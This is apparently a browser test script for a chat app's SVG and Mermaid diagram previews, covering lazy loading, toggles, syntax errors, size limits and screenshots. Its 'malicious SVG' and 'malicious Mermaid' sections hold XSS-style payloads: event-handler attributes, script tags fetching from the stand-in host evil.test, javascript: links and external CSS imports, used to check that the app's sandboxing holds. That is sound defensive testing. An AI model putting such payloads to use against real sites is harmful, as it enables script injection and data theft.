// The chat page's SVG and Mermaid previews in a real browser (Edge, same engine as WebView2), under the app's real CSP.
//   node tools/proof-chat-preview.mjs <output directory> [browser channel, default msedge]
// How the page is served, and what fails the run by itself: ui-in-edge.mjs. The conversations themselves: proof-chats.mjs.
import assert from 'node:assert/strict';
import { mkdirSync } from 'node:fs';
import { resolve } from 'node:path';
import { openUi } from './ui-in-edge.mjs';

const out = resolve(process.argv[2] || 'tmp/chat-preview');
mkdirSync(out, { recursive: true });

const SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 260 80" width="260" height="80">
  <rect x="4" y="4" width="252" height="72" rx="12" fill="#EDEEEE"/>
  <circle cx="46" cy="40" r="20" fill="#161718"/>
  <path d="M38 40 l6 6 l12 -14" stroke="#fff" stroke-width="3" fill="none"/>
  <text x="86" y="44" font-size="15" fill="#161718">SVG 预览测试</text>
</svg>`;
const FLOW = `flowchart TD
  A[开始] --> B{能吃吗}
  B -->|能| C[吃]
  B -->|不能| D[不吃]`;
const SEQUENCE = `sequenceDiagram
  participant 用户
  participant 服务器
  用户->>服务器: 请求数据
  服务器-->>用户: 返回结果
  Note over 用户,服务器: 加密传输`;
const LONG_FLOW = `flowchart LR
  A[备份照片] --> B{电量 ≥ 50%?}
  B -->|是| C[拷贝固件到卡根目录]
  B -->|否| D[先充电]
  D --> B
  C --> E[按住 DISP/BACK 开机升级]
  E --> F[完成后格式化卡]`;
const fenced = (lang, code) => '```' + lang + '\n' + code + '\n```';

const u = await openUi({ channel: process.argv[3] || 'msedge' });
const { browser, page, lang, theme, frame } = u;
const requests = [];
page.on('request', (r) => requests.push(r.url()));
const mermaidRequests = () => requests.filter((url) => /\/third-party\/mermaid\/mermaid\.min\.js(\?|$)/.test(url)).length;
try {
  const messages = (list) => page.evaluate(async (list) => {
    const { S } = window.__plinth, { blank } = await import('/js/screens/chat/chats.js');
    S.chat = { ...blank(), messages: list.map((m, i) => ({ id: i + 1, ...m })) };
    (await import('/js/store.js')).notify('chat');
  }, list);
  const one = (content, more = {}) => messages([{ role: 'assistant', model: 'Qwen3.5-9B', content, done: true, ...more }]);
  const previewButton = () => page.locator('[data-action="chat-preview"]');
  const previewPanel = () => page.locator('.md-preview');
  const imageReady = () => page.waitForFunction(() => {
    const img = document.querySelector('.md-preview img.md-preview-img');
    return !!img && img.complete && img.naturalWidth > 0 && img.naturalHeight > 0;
  });
  const errorText = () => page.locator('.md-preview .md-preview-error').innerText();

  /* ---------- only svg and mermaid, only when the reply is finished ---------- */
  await messages([
    { role: 'assistant', model: 'm', content: `${fenced('js', 'const a = 1;')}\n\n${fenced('svg', SVG)}\n\n${fenced('mermaid', FLOW)}`, done: true },
  ]);
  await frame();
  assert.equal(await previewButton().count(), 2, 'svg and mermaid blocks have a preview button, js does not');
  assert.equal(await page.locator('[data-action="chat-copy-code"]').count(), 3, 'every block keeps its copy button');
  assert.equal(await previewButton().nth(0).getAttribute('aria-expanded'), 'false');
  assert.equal(await previewPanel().count(), 0, 'nothing is expanded before a click');

  // A streaming reply has no preview button; it appears when the reply ends.
  await page.evaluate(() => document.querySelector('[data-action="chats-new"]').click());
  await page.evaluate(async () => {
    const { S } = window.__plinth, { blank } = await import('/js/screens/chat/chats.js');
    S.chat = { ...blank(), busy: true, messages: [
      { id: 1, role: 'user', content: 'draw', done: true },
      { id: 2, role: 'assistant', model: 'm', content: '```mermaid\n' + 'flowchart TD\n  A[开始] --> B[结束]', done: false },
    ] };
    (await import('/js/store.js')).notify('chat');
  });
  await frame();
  assert.equal(await previewButton().count(), 0, 'no preview button while streaming');
  await page.evaluate(() => {
    const { S } = window.__plinth;
    const m = S.chat.messages[1];
    m.content = '```mermaid\nflowchart TD\n  A[开始] --> B[结束]\n```';
    m.done = true; S.chat.busy = false;
    import('/js/store.js').then((s) => s.notify('chat'));
  });
  await page.waitForSelector('[data-action="chat-preview"]');
  assert.equal(await previewButton().count(), 1, 'the button appears once the reply is finished');

  /* ---------- lazy loading and the preview toggle (SVG) ---------- */
  assert.equal(mermaidRequests(), 0, 'Mermaid is not loaded before a mermaid preview is opened');
  await one(fenced('svg', SVG));
  await frame();
  await previewButton().click();
  await imageReady();
  assert.equal(await previewButton().getAttribute('aria-expanded'), 'true');
  assert.match(await previewButton().innerText(), /Hide preview/);
  const svgImage = await page.evaluate(() => {
    const img = document.querySelector('.md-preview img.md-preview-img');
    return { src: img.src.startsWith('data:image/svg+xml;base64,'), alt: img.alt, w: img.naturalWidth, h: img.naturalHeight };
  });
  assert.deepEqual(svgImage, { src: true, alt: 'SVG preview', w: 260, h: 80 });
  assert.match(await page.locator('.md-preview').innerText(), /scripts do not run/);
  await previewButton().click();
  assert.equal(await previewPanel().count(), 0, 'a second click puts the preview away');
  assert.equal(await previewButton().getAttribute('aria-expanded'), 'false');
  assert.match(await previewButton().innerText(), /Preview/);

  /* ---------- the pinned Mermaid file loads on demand and draws in the page ---------- */
  await one(fenced('mermaid', FLOW));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview[data-kind="mermaid"] img.md-preview-img');
  await imageReady();
  assert.equal(mermaidRequests(), 1, 'the Mermaid file is loaded once, from the app itself');
  assert.equal(await page.evaluate(() => document.querySelectorAll('.md-preview script, .md-preview iframe, .md-preview foreignObject').length), 0);
  const flowImage = await page.evaluate(() => {
    const img = document.querySelector('.md-preview img.md-preview-img');
    return { src: img.src.startsWith('data:image/svg+xml;base64,'), alt: img.alt, w: img.naturalWidth, h: img.naturalHeight };
  });
  assert.equal(flowImage.src, true);
  assert.equal(flowImage.alt, 'Diagram preview');
  assert.ok(flowImage.w > 100 && flowImage.h > 100, `flow chart has a real size: ${JSON.stringify(flowImage)}`);
  assert.match(await page.locator('.md-preview').innerText(), /scripts do not run/);
  // the Mermaid library does not leave its own nodes in the page
  assert.equal(await page.evaluate(() => document.querySelectorAll('body > svg, body > div[id^="dplinth"]').length), 0);

  /* ---------- malicious SVG: no script or event runs, no external request is made ---------- */
  const evilSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 100" onload="window.svgHit=1">
    <script>window.svgHit=2; fetch('https://evil.test/script.js')</script>
    <rect width="200" height="100" fill="#EDEEEE" onload="window.svgHit=3" onerror="window.svgHit=4"/>
    <image href="https://evil.test/pic.png" width="10" height="10" onerror="window.svgHit=5"/>
    <a href="javascript:window.svgHit=6"><text x="10" y="30">x</text></a>
    <foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.test/fo.png" onerror="window.svgHit=7"/></body></foreignObject>
    <style>@import url(https://evil.test/style.css); rect { fill: url(https://evil.test/fill.svg#x); }</style>
  </svg>`;
  await one(fenced('svg', evilSvg));
  await frame();
  const beforeEvil = requests.length;
  await previewButton().click();
  await imageReady();
  await page.waitForTimeout(400);
  assert.equal(await page.evaluate(() => window.svgHit), undefined, 'SVG scripts and event attributes did not run');
  assert.deepEqual(requests.slice(beforeEvil).filter((url) => !url.startsWith('data:')), [], 'the SVG made no network request');
  assert.equal(await page.evaluate(() => document.querySelectorAll('.md-preview script, .md-preview img[src^="http"]').length), 0);
  await previewButton().click();

  /* ---------- malicious Mermaid labels stay static text ---------- */
  const evilMermaid = `flowchart TD
  A["<script>window.mmHit=1</script>"] --> B[<img src=x onerror="window.mmHit=2">]
  click A "https://evil.test/click"`;
  await one(fenced('mermaid', evilMermaid));
  await frame();
  const beforeEvilMm = requests.length;
  await previewButton().click();
  await imageReady();
  await page.waitForTimeout(400);
  assert.equal(await page.evaluate(() => window.mmHit), undefined, 'Mermaid labels did not run');
  assert.deepEqual(requests.slice(beforeEvilMm).filter((url) => !url.startsWith('data:')), [], 'the diagram made no network request');
  await previewButton().click();

  /* ---------- bad syntax: short reason, source and copy button stay ---------- */
  await lang('en');
  await one(fenced('mermaid', 'flowchart TD\n  A[开始 --> B'));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  const mmError = await errorText();
  assert.match(mmError, /Diagram syntax error: can't preview/);
  assert.match(mmError, /Unclosed node label|line 2/i);
  assert.equal(await page.locator('.md-code pre code').innerText(), 'flowchart TD\n  A[开始 --> B', 'the source stays');
  await page.evaluate(() => { window.copied.length = 0; });
  await page.locator('[data-action="chat-copy-code"]').click();
  assert.deepEqual(await page.evaluate(() => window.copied), ['flowchart TD\n  A[开始 --> B'], 'copy still copies the source');
  await previewButton().click();

  await one(fenced('svg', '<svg><rect></svg>'));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  const svgError = await errorText();
  assert.match(svgError, /SVG syntax error: can't preview/);
  assert.match(svgError, /Opening and ending tag mismatch|line 1/i);
  assert.match(await page.locator('.md-code pre code').innerText(), /<svg><rect><\/svg>/);
  assert.equal(await page.locator('[data-action="chat-copy-code"]').count(), 1);
  await previewButton().click();

  /* ---------- very large diagrams: a big one draws, oversized ones say why quickly ---------- */
  const tooBigMermaid = 'flowchart TD\n' + '  A[很长的节点内容] --> B[另一个节点]\n'.repeat(2500);
  assert.ok(tooBigMermaid.length > 50_000);
  await one(fenced('mermaid', tooBigMermaid));
  await frame();
  const beforeBig = mermaidRequests();
  const tBig = Date.now();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  assert.match(await errorText(), /Too large to preview/);
  assert.ok(Date.now() - tBig < 3000, 'oversized Mermaid is refused without rendering');
  assert.equal(mermaidRequests(), beforeBig, 'oversized Mermaid is refused before loading the file');
  assert.equal(await page.locator('.md-code pre code').innerText(), tooBigMermaid, 'the huge source stays');
  await previewButton().click();

  const tooBigSvg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10">' + '<rect width="1" height="1"/>'.repeat(20_000) + '</svg>';
  assert.ok(tooBigSvg.length > 500_000);
  await one(fenced('svg', tooBigSvg));
  await frame();
  await previewButton().click();
  await page.waitForSelector('.md-preview .md-preview-error');
  assert.match(await errorText(), /Too large to preview/);
  assert.equal(await page.locator('.md-code pre code').innerText(), tooBigSvg);
  await previewButton().click();

  // A large but allowed diagram still draws, without freezing the page.
  const bigFlow = 'flowchart TD\n' + Array.from({ length: 300 }, (_, i) => `  N${i}[节点${i} 步骤处理]` + (i ? `\n  N${i - 1} --> N${i}` : '')).join('\n');
  await one(fenced('mermaid', bigFlow));
  await frame();
  const started = Date.now();
  await previewButton().click();
  await imageReady();
  const bigDim = await page.evaluate(() => { const i = document.querySelector('.md-preview img.md-preview-img'); return [i.naturalWidth, i.naturalHeight]; });
  assert.ok(bigDim[0] > 0 && bigDim[1] > 1000, `large diagram drew: ${JSON.stringify(bigDim)}`);
  assert.ok(Date.now() - started < 15_000, 'large diagram drew in bounded time');
  await previewButton().click();

  /* ---------- screenshots: Chinese nodes, flowchart, sequence, light and dark ---------- */
  await lang('zh-CN');
  await theme('light');
  await one(`流程图：\n\n${fenced('mermaid', LONG_FLOW)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-flow-zh-light.png') });

  await one(`时序图：\n\n${fenced('mermaid', SEQUENCE)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-sequence-zh-light.png') });

  await theme('dark');
  await one(`流程图（深色）：\n\n${fenced('mermaid', LONG_FLOW)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-flow-zh-dark.png') });

  await theme('light');
  await one(`SVG：\n\n${fenced('svg', SVG)}`);
  await frame();
  await previewButton().click();
  await imageReady();
  await page.evaluate(() => document.querySelector('.reply-block').scrollIntoView({ block: 'start' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-svg-zh-light.png') });

  u.done();
  console.log(`ok: ${browser.version()}, screenshots in ${out}`);
} finally { await browser.close(); }
